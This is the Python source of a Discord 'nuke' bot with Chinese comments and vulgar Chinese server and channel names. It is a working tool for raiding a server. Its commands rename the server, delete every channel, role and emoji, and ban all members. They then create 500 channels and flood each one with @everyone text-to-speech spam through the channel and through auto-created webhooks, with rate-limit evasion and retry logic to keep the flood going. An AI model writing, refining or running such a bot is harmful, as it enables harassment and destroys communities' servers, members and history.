import asyncio
import random
import time

import aiohttp
import discord
from aiolimiter import AsyncLimiter
from discord.ext import commands

# == config ==
command_prefix = "!"
command_name = "nuke"
dall_name = "dall"

server_name = "雞巴"
server_icon = "your_icon_url_here"  # 圖示 URL，空字串 = 不改圖示

channel_name = "吃我雞巴"
webhook_name = "幹垃圾群組"
spam_msg = "@everyone @here\n吃我雞巴"

webhook_max_attempts = 20

bot_max_rps = 48            # bot 自身請求上限
webhook_max_rps = 0         # webhook 發送上限，0 = 完全不限
webhook_create_rps = 0      # webhook 建立節奏，0 = 只靠各自退避

# 圖示下載
icon_download_attempts = 5
icon_download_timeout = 15
icon_max_bytes = 256 * 1024  # Discord 圖示上限 256KB

# ============

bot = commands.Bot(command_prefix=command_prefix, intents=discord.Intents.all(), help_command=None)
token = ""

# ---- 分流限流：webhook 執行不吃 bot 的 48/s ----
bot_limiter = AsyncLimiter(max_rate=bot_max_rps, time_period=1)
webhook_limiter = AsyncLimiter(max_rate=webhook_max_rps, time_period=1) if webhook_max_rps else None
create_limiter = AsyncLimiter(max_rate=webhook_create_rps, time_period=1) if webhook_create_rps else None
_original_request = bot.http.request


def _is_webhook_exec(route):
    # /webhooks/{id}/{token} 才算；/channels/{id}/webhooks 是建立，走 bot_limiter
    return "/webhooks/" in (getattr(route, "path", "") or "")


async def rate_limited_request(*args, **kwargs):
    route = args[0] if args else kwargs.get("route")
    if _is_webhook_exec(route):
        if webhook_limiter is None:
            return await _original_request(*args, **kwargs)
        async with webhook_limiter:
            return await _original_request(*args, **kwargs)
    async with bot_limiter:
        return await _original_request(*args, **kwargs)


bot.http.request = rate_limited_request
# ------------------------------------------------

_tasks = set()


def _spawn(coro):
    """建立 task 並保留參照，避免被 GC 回收。"""
    task = asyncio.create_task(coro)
    _tasks.add(task)
    task.add_done_callback(_tasks.discard)
    return task


def _retry_after(e, default=5.0):
    """取出 429 的 Retry-After，加上抖動，只給自己用。"""
    try:
        wait = float(e.response.headers.get("Retry-After", default))
    except Exception:
        wait = default
    return wait + random.uniform(0.2, 0.6)


# ---- 圖示下載 ----

icon_bytes = None
icon_lock = asyncio.Lock()


async def download_icon():
    """下載 server_icon，成功回傳 bytes，失敗回傳 None（不拋例外）。"""
    if not server_icon:
        return None

    last_error = "未知錯誤"
    timeout = aiohttp.ClientTimeout(total=icon_download_timeout)

    for attempt in range(1, icon_download_attempts + 1):
        try:
            async with aiohttp.ClientSession(timeout=timeout) as session:
                async with session.get(server_icon, allow_redirects=True) as resp:
                    if resp.status != 200:
                        last_error = f"HTTP {resp.status}"
                    else:
                        data = await resp.read()
                        if not data:
                            last_error = "空檔案"
                        elif len(data) > icon_max_bytes:
                            last_error = f"檔案過大（{len(data)} bytes > {icon_max_bytes}）"
                        else:
                            ctype = (resp.headers.get("Content-Type") or "").split(";")[0].strip().lower()
                            if ctype and not ctype.startswith("image/"):
                                last_error = f"非圖片 Content-Type：{ctype}"
                            else:
                                print(f"[圖示] 下載成功（{len(data)} bytes，{ctype or 'unknown'}）")
                                return data
        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            last_error = repr(e)
        except Exception as e:  # 保險，避免奇怪的東西中斷整個流程
            last_error = repr(e)

        print(f"[圖示] 第 {attempt}/{icon_download_attempts} 次下載失敗：{last_error}")
        if attempt < icon_download_attempts:
            await asyncio.sleep(min(2 ** (attempt - 1), 10) + random.uniform(0.2, 0.6))

    print(f"[圖示] 全部失敗，這次不加圖示：{last_error}")
    return None


async def ensure_icon():
    """有快取就用快取，沒有才下載（加鎖避免併發重複下載）。"""
    global icon_bytes
    if icon_bytes is not None:
        return icon_bytes
    async with icon_lock:
        if icon_bytes is None:
            icon_bytes = await download_icon()
    return icon_bytes


async def apply_guild_edit(ctx):
    """改伺服器名稱／通知等級；圖示有拿到才一起改，失敗就退回只改名。"""
    icon = await ensure_icon()
    kwargs = {
        "name": server_name,
        "default_notifications": discord.NotificationLevel.all_messages,
    }
    if icon:
        try:
            await ctx.guild.edit(icon=icon, **kwargs)
            return
        except discord.HTTPException as e:
            print(f"[圖示] 設定失敗（{e!r}），改為只改名／通知等級")
    await ctx.guild.edit(**kwargs)


@bot.event
async def on_ready():
    print(f"您的炸群機器人 {bot.user} 已準備")
    print(f"清空成員/身分組/表情：{command_prefix}{dall_name}")
    print(f"頻道洗版：{command_prefix}{command_name}")
    _spawn(ensure_icon())  # 先預抓圖示，指令執行時就不用等


# ---- 刪除：先蒐集，再一次 gather ----

async def delete_channel(ctx):
    await asyncio.gather(
        *(c.delete() for c in list(ctx.guild.channels)),
        return_exceptions=True,
    )


async def delete_role(ctx):
    await asyncio.gather(
        *(r.delete() for r in ctx.guild.roles if not r.is_default()),
        return_exceptions=True,
    )


async def ban_member(ctx):
    await asyncio.gather(
        *(m.ban() for m in list(ctx.guild.members)),
        return_exceptions=True,
    )


async def delete_emoji(ctx):
    await asyncio.gather(
        *(e.delete() for e in list(ctx.guild.emojis)),
        return_exceptions=True,
    )


# ---- 建立 ----

async def create_channels(ctx):
    try:
        return await ctx.guild.create_text_channel(name=channel_name)
    except Exception as e:
        print(f"[建立頻道失敗] {e!r}")
        return None


async def extra(ctx):
    tasks = []
    for _ in range(500):
        tasks.append(asyncio.create_task(create_channels(ctx)))
    await asyncio.gather(*tasks, return_exceptions=True)


@bot.command(name=command_name)
async def nuke(ctx):
    await apply_guild_edit(ctx)

    await delete_channel(ctx)
    await asyncio.sleep(1)
    await extra(ctx)


@bot.command(name=dall_name)
async def dall(ctx):
    await apply_guild_edit(ctx)

    await asyncio.gather(
        delete_role(ctx),
        ban_member(ctx),
        delete_emoji(ctx),
    )


@bot.command(name="icon")
async def icon_cmd(ctx):
    """手動重抓圖示（預抓失敗時用）。"""
    global icon_bytes
    async with icon_lock:
        icon_bytes = await download_icon()
    if icon_bytes:
        await ctx.send(f"圖示已下載（{len(icon_bytes)} bytes）")
    else:
        await ctx.send("圖示下載失敗，詳情看 console")


# ---- webhook 建立：無鎖，429 只影響自己 ----

async def create_webhook_with_retry(channel):
    attempts = 0

    while True:
        if channel.guild.get_channel(channel.id) is None:
            print(f"[跳過] {channel.name} 已被刪除")
            return None

        sleep_for = 0.0

        try:
            if create_limiter is not None:
                async with create_limiter:
                    wh = await channel.create_webhook(name=webhook_name)
            else:
                wh = await channel.create_webhook(name=webhook_name)

        except discord.RateLimited as e:
            sleep_for = _retry_after(e)
            print(f"[限流] {channel.name} 等 {sleep_for:.2f}s")

        except discord.Forbidden:
            print(f"[放棄] {channel.name} 沒有建立 webhook 的權限")
            return None

        except discord.NotFound:
            print(f"[跳過] {channel.name} 已消失")
            return None

        except discord.HTTPException as e:
            if e.status == 429:
                sleep_for = _retry_after(e)
                print(f"[限流] {channel.name} 等 {sleep_for:.2f}s")
            else:
                attempts += 1
                if attempts > webhook_max_attempts:
                    print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                    return None
                print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
                sleep_for = 1.0

        except (aiohttp.ClientError, asyncio.TimeoutError) as e:
            attempts += 1
            if attempts > webhook_max_attempts:
                print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                return None
            print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
            sleep_for = 1.0

        else:
            return wh

        await asyncio.sleep(sleep_for)


# ---- 洗版：每支 webhook 各自一條迴圈，誰慢誰卡自己 ----

async def spam(channel):
    webhooks = []
    cooldowns = {}              # webhook.id -> 冷卻結束時間（monotonic）
    state = {"stop": False}
    acquiring = 0

    async def acquire():
        nonlocal acquiring
        acquiring += 1
        try:
            wh = await create_webhook_with_retry(channel)
            if wh is not None and not state["stop"]:
                webhooks.append(wh)
                print(f"[加入] {channel.name} 的 webhook 已加入發送（共 {len(webhooks)} 支）")
                _spawn(webhook_loop(wh))
        finally:
            acquiring -= 1

    async def webhook_loop(wh):
        while True:
            if state["stop"]:
                return
            wait = cooldowns.get(wh.id, 0.0) - time.monotonic()
            if wait > 0:
                await asyncio.sleep(wait + random.uniform(0.02, 0.1))
                continue
            try:
                await wh.send(spam_msg, tts=True)
            except discord.NotFound:
                print(f"[移除] {channel.name} 的 webhook 失效，重新建立")
                if wh in webhooks:
                    webhooks.remove(wh)
                cooldowns.pop(wh.id, None)
                if acquiring == 0 and not state["stop"]:
                    _spawn(acquire())
                return
            except discord.Forbidden:
                print(f"[移除] {channel.name} 的 webhook 沒有權限")
                if wh in webhooks:
                    webhooks.remove(wh)
                cooldowns.pop(wh.id, None)
                return
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = _retry_after(e)
                    cooldowns[wh.id] = time.monotonic() + wait
                    print(f"[限流] {channel.name} 的 webhook 冷卻 {wait:.2f}s")
                else:
                    cooldowns[wh.id] = time.monotonic() + 1.0
            except (aiohttp.ClientError, asyncio.TimeoutError):
                cooldowns[wh.id] = time.monotonic() + 1.0

    async def channel_loop():
        while True:
            if state["stop"]:
                return
            try:
                await channel.send(spam_msg, tts=True)
            except (discord.NotFound, discord.Forbidden) as e:
                print(f"[停止] {channel.name}：{e!r}")
                state["stop"] = True
                return
            except discord.HTTPException as e:
                if e.status == 429:
                    wait = _retry_after(e)
                    print(f"[限流] 頻道 {channel.name} 等 {wait:.2f}s")
                    await asyncio.sleep(wait)
                else:
                    await asyncio.sleep(1.0)
            except (aiohttp.ClientError, asyncio.TimeoutError):
                await asyncio.sleep(1.0)

    _spawn(channel_loop())
    _spawn(acquire())


@bot.event
async def on_guild_channel_create(channel):
    if not isinstance(channel, discord.TextChannel):
        return
    _spawn(spam(channel))


if __name__ == "__main__":
    bot.run(token)
